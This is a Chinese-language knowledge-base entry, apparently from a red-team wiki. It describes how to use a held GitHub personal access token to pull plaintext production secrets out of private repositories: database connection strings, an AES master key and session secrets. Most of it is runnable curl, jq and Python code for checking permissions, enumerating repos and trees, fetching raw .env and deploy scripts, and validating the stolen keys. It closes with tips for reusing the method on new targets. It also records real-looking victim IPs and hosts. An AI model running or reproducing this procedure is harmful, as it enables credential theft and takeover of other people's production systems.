# GitHub PAT → 私有仓 contents API 明文凭据外取（生产 DSN + AES 主密钥）

## 一句话

已持有一枚对某私有仓带 `admin/push` 的 GitHub PAT 时，**contents API 一发只读 GET** 就能拿回仓库里的 `backend/.env`、`backend/scripts/deploy-*.sh`、`.env.development` 原文，其中常是完整生产 PostgreSQL DSN（scheme+user:pass@host:port/db）、64 hex 的 AES-256 主密钥、NextAuth `AUTH_SECRET`；部署脚本还会把 `SERVER=root@<ip>` 与凭据写在同一个文件里 ⇒ **凭据与主机成对泄露**。

本条不是"PAT 本身怎么泄露的"，而是 **拿到 PAT 之后的取凭据范式**：怎么判权、怎么枚举文件、怎么取原文、怎么证明是真密钥而不是模板占位。PAT 从哪来见 kb#28281（GitOps 仓明文 base64 Secret → PAT）、kb#28095（同 owner 公开兄弟仓 → 私有仓结构反推）。

## 前置条件

- 一枚 GitHub PAT，对目标私有仓具备 `admin` 或 `push`（classic `ghp_` 40 字符；fine-grained 需勾 `Contents: Read`）；
- **只需只读 contents 权限**，不需要写、不需要 Actions；
- 一台能直连 `api.github.com` 的主机（`curl --noproxy '*'`，走 mitm 代理会改写/截断响应）；
- 全程只读：不 push、不 fork、不改仓、不触发 workflow。串行 ≥1.5s（认证配额 5000/h，够用但别并发）。

## 复现步骤

### S0 判权（2 发，先确认"这枚 PAT 能读哪些仓"）

```bash
TOK='<gh_pat>'; API=https://api.github.com
CU=(--noproxy '*' -sS -m 25 -H "Authorization: Bearer $TOK" -H 'Accept: application/vnd.github+json')

curl "${CU[@]}" "$API/repos/<owner>/<repo>" | jq '{private,default_branch,size,permissions}'
curl "${CU[@]}" "$API/user" | jq '{login,id}'
```

判据：

- `private=true` + `permissions.admin=true`（或至少 `push=true`）⇒ 该仓对本 PAT 全可读；
- `/user` 的 `login` 与目标 owner 一致 ⇒ 这是账号本人 token，覆盖面通常是**该账号全部私有仓**。

### S1 列面：该 PAT 覆盖多少私有仓（换目标时用来找同类仓）

```bash
for p in 1 2 3 4 5 6 7 8 9 10 11 12; do
  curl "${CU[@]}" \
    "$API/user/repos?affiliation=owner,collaborator,organization_member&per_page=100&sort=updated&direction=desc&page=$p" \
    -o repos.$p.json
  sleep 1.5
done
jq -s 'add|map(select(.private))|length' repos.*.json
jq -s 'add|map(select(.private))[]|{full_name,size,default_branch,admin:.permissions.admin}' repos.*.json | head -80
```

本实例：12 页去重 **1126 个仓**，`ou-er-ban` 条目 `private=true / permissions.admin=true / push=true / size=117728 / default_branch=main`。
这一步就是"能拿多少仓"的地图，别只盯一个仓。

### S2 找凭据文件（tree 枚举，1 发）

```bash
curl "${CU[@]}" "$API/repos/<owner>/<repo>/git/trees/<branch>?recursive=1" \
 | jq -r '.tree[].path' \
 | grep -Ei '(^|/)\.env($|\.)|deploy.*\.(sh|yml|yaml)|docker-compose|secret|credential|\.pem$|\.p12$'
```

优先顺序：`.env` → `.env.<env>` → `scripts/deploy-*.sh` → `docker-compose*.yml` → CI 配置。部署脚本经常是**最大的金矿**（凭据默认值 + 目标主机地址同文件）。

### S3 取原文（决定性一步）

```bash
raw(){ curl "${CU[@]}" -H 'Accept: application/vnd.github.raw' \
        "$API/repos/<owner>/<repo>/contents/$1" -o "$2" -w "%{http_code} %{size_download}\n"; }

raw backend/.env                             env.out
raw backend/scripts/deploy-backend-<ip>.sh   deploy.out
raw .env.development                         dev.out
```

**必须带 `Accept: application/vnd.github.raw`**，否则 contents API 默认返回 `{"content":"<base64>","encoding":"base64"}`。
落盘一律 `chmod 600`，原值只留在 0600 文件里，**不进终端、不进报告、不进知识库正文**。

### S4 只记结构与长度（脱敏解析）

```python
from urllib.parse import urlsplit
import hashlib

for f in ('env.out', 'deploy.out', 'dev.out'):
    try:
        txt = open(f, errors='replace').read()
    except FileNotFoundError:
        continue
    for ln in txt.splitlines():
        ln = ln.strip()
        if '=' not in ln or ln.startswith('#'):
            continue
        k, v = ln.split('=', 1)
        v = v.strip().strip('"\'')
        if 'DATABASE_URL' in k and '://' in v:
            u = urlsplit(v)
            print(f, k, 'scheme', u.scheme, 'user', u.username,
                  'pw_len', len(u.password or ''), 'host', u.hostname,
                  'port', u.port, 'db', u.path.lstrip('/'))
        elif any(t in k.upper() for t in ('KEY', 'SECRET', 'PASSWORD', 'TOKEN')):
            print(f, k, 'len', len(v), 'sha256', hashlib.sha256(v.encode()).hexdigest()[:16])
```

输出只应出现 `pw_len=48 / host=... / sha256=0376bead...` 这种元数据。

### S5 判真伪：跨文件一致性 = 真密钥（本条最重要的一条判据）

```bash
grep -nE 'SERVER=|root@|rsync|scp|ssh ' deploy.out
python3 -c "
import hashlib,re
pats=[r'ENCRYPTION_KEY\s*=\s*\"?([0-9a-fA-F]{32,})',r'AES[_-]?KEY\s*=\s*\"?([^\"\s]+)']
import sys
for f in ('env.out','deploy.out'):
    t=open(f,errors='replace').read()
    for p in pats:
        for m in re.findall(p,t): print(f, len(m), hashlib.sha256(m.encode()).hexdigest()[:16])
"
```

判定链（缺一条都不能说"真生产密钥"）：

1. 同一 `ENCRYPTION_KEY` 的 sha256 在 `.env` 与 `deploy-*.sh` **两处完全一致** ⇒ 不是占位符，是**跨环境复用的生产主密钥**，可解既有密文；
2. `DATABASE_URL` 能被 `urlsplit` 完整解析出 scheme/user/password/host/port/db 六要素 ⇒ 是**可直接用的完整 DSN**，不是半截串；
3. 部署脚本同一文件里有 `SERVER="${SERVER:-root@<ip>}"` ⇒ **凭据与主机成对**，横向不用另找入口；
4. 多个独立文件（`.env`、`.env.development`、两套 `deploy-*.sh`）分别命中 ⇒ "4 处独立泄露"，不是单点笔误。

本实例产出：2 组明文生产 PG 连接串（Supabase pooler `postgres.<ref>@aws-1-ap-southeast-1.pooler.supabase.com:6543/postgres` 16 位口令；`<user>@161.97.103.117:5432/<db>` 48 位口令）+ 64 位 hex AES 主密钥（两处一致）+ 21 位 NextAuth `AUTH_SECRET` + 部署目标 `root@89.167.51.48`。

### S6 旁路面（各 1 发，判 CI 侧是否另有独立凭据）

```bash
curl "${CU[@]}" "$API/repos/<owner>/<repo>/actions/secrets"
curl "${CU[@]}" "$API/repos/<owner>/<repo>/hooks"
curl "${CU[@]}" "$API/repos/<owner>/<repo>/keys"
curl "${CU[@]}" "$API/repos/<owner>/<repo>/deployments"
curl "${CU[@]}" "$API/repos/<owner>/<repo>/secret-scanning/alerts"
```

本实例：`actions/secrets` `total_count=2`（仅 `REGISTRY_USERNAME`/`REGISTRY_PASSWORD`，值不可读）；`hooks`/`keys`/`deployments` 全为空数组；`secret-scanning/alerts` 回 `"Secret scanning is disabled on this repository."`
⇒ **平台没开 secret scanning，别指望有自动告警**，这条可以写进报告的影响面。

## 判据清单

1. `GET /repos/<o>/<r>` → 200，`private=true` 且 `permissions.admin|push=true`；
2. `GET /contents/<path>` 带 `Accept: application/vnd.github.raw` → 200 且有实质长度（本实例 382B / 2598B / 1729B），正文是 `KEY=VALUE` 形态；
3. `DATABASE_URL` 六要素可解析（scheme/user/password/host/port/db）且 `pw_len>0`；
4. 同一 `*KEY*` 值在 ≥2 个文件里 sha256 一致；
5. 部署脚本同文件出现 `root@<ip>` / `SERVER=` / `scp|rsync|ssh` ⇒ 凭据主机成对。

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 404 `Not Found` | PAT 无该仓读权（scope 不含 `repo`）、owner/仓名大小写不对；或组织开了 SAML SSO 而 PAT 未授权 |
| 403 `Resource not accessible by personal access token` | fine-grained token 没勾 `Contents: Read`；补权限后重试 |
| 403 + `X-RateLimit-Remaining: 0` | 打满 5000/h；串行 + `sleep 1.5`，别并发 |
| 200 但正文是 `{"content":"...","encoding":"base64"}` | 忘了 `Accept: application/vnd.github.raw`；要么补头，要么本地 base64 解 |
| 取回 0 字节 / 403 | 文件 >1MB，contents API 不返回内容；改用 `git/blobs/<sha>`（tree 里拿 sha）或 `download_url` |
| 读到 `change_me` / `xxxx` / `${VAR:-}` 空默认 | 是模板或占位符；看是否有**第二处同值**，单点空值不算泄露 |
| 只 grep 到 `ghp_` 字面 | 凭据常以 base64 或分段拼接存在（`ENCRYPTION_KEY` 是 hex，DSN 混在 URL 里）；先按字段名 grep，别只按前缀 |
| 仓库里 `.env` 是 `.env.example` | 顺 tree 找无 `.example` 后缀的同名文件、`scripts/`、`docker/`、CI 目录 |

## 影响边界（必须如实写）

- **坐实**：只读 API 即可取到完整 DSN、AES 主密钥、会话签名密钥，且凭据与目标主机成对出现 ⇒ 具备"生产数据库接管 + 文件加密面解密 + 主机登录"的完整前置。
- **未做**：本实例中出现的 4 个主机（PG 直连 IP:5432、Supabase pooler 域名:6543、`root@<ip>`、内网 registry）均在授权范围外，**未发起任何连接或登录**，因此凭据"可用性"未实测，只能写"非空完整凭据"。
- 结论措辞纪律：只做过读取 ⇒ 写"凭据完整且与主机成对"，**不能**写"已接管生产库"。

## 复用要点（换目标时）

- 换 `<owner>/<repo>`，其余流程不变；`/user/repos` 那 12 页是找同类仓的入口。
- 尽量一次 tree 枚举 + 一次 raw 批量取，别对 contents 逐目录爬（配额与噪音都受不了）。
- 先找 `deploy*` 脚本再找 `.env`：脚本里通常同时有凭据默认值和目标主机，成对价值最高。
- 判定真伪永远看**跨文件一致性**，不看字段名好不好听。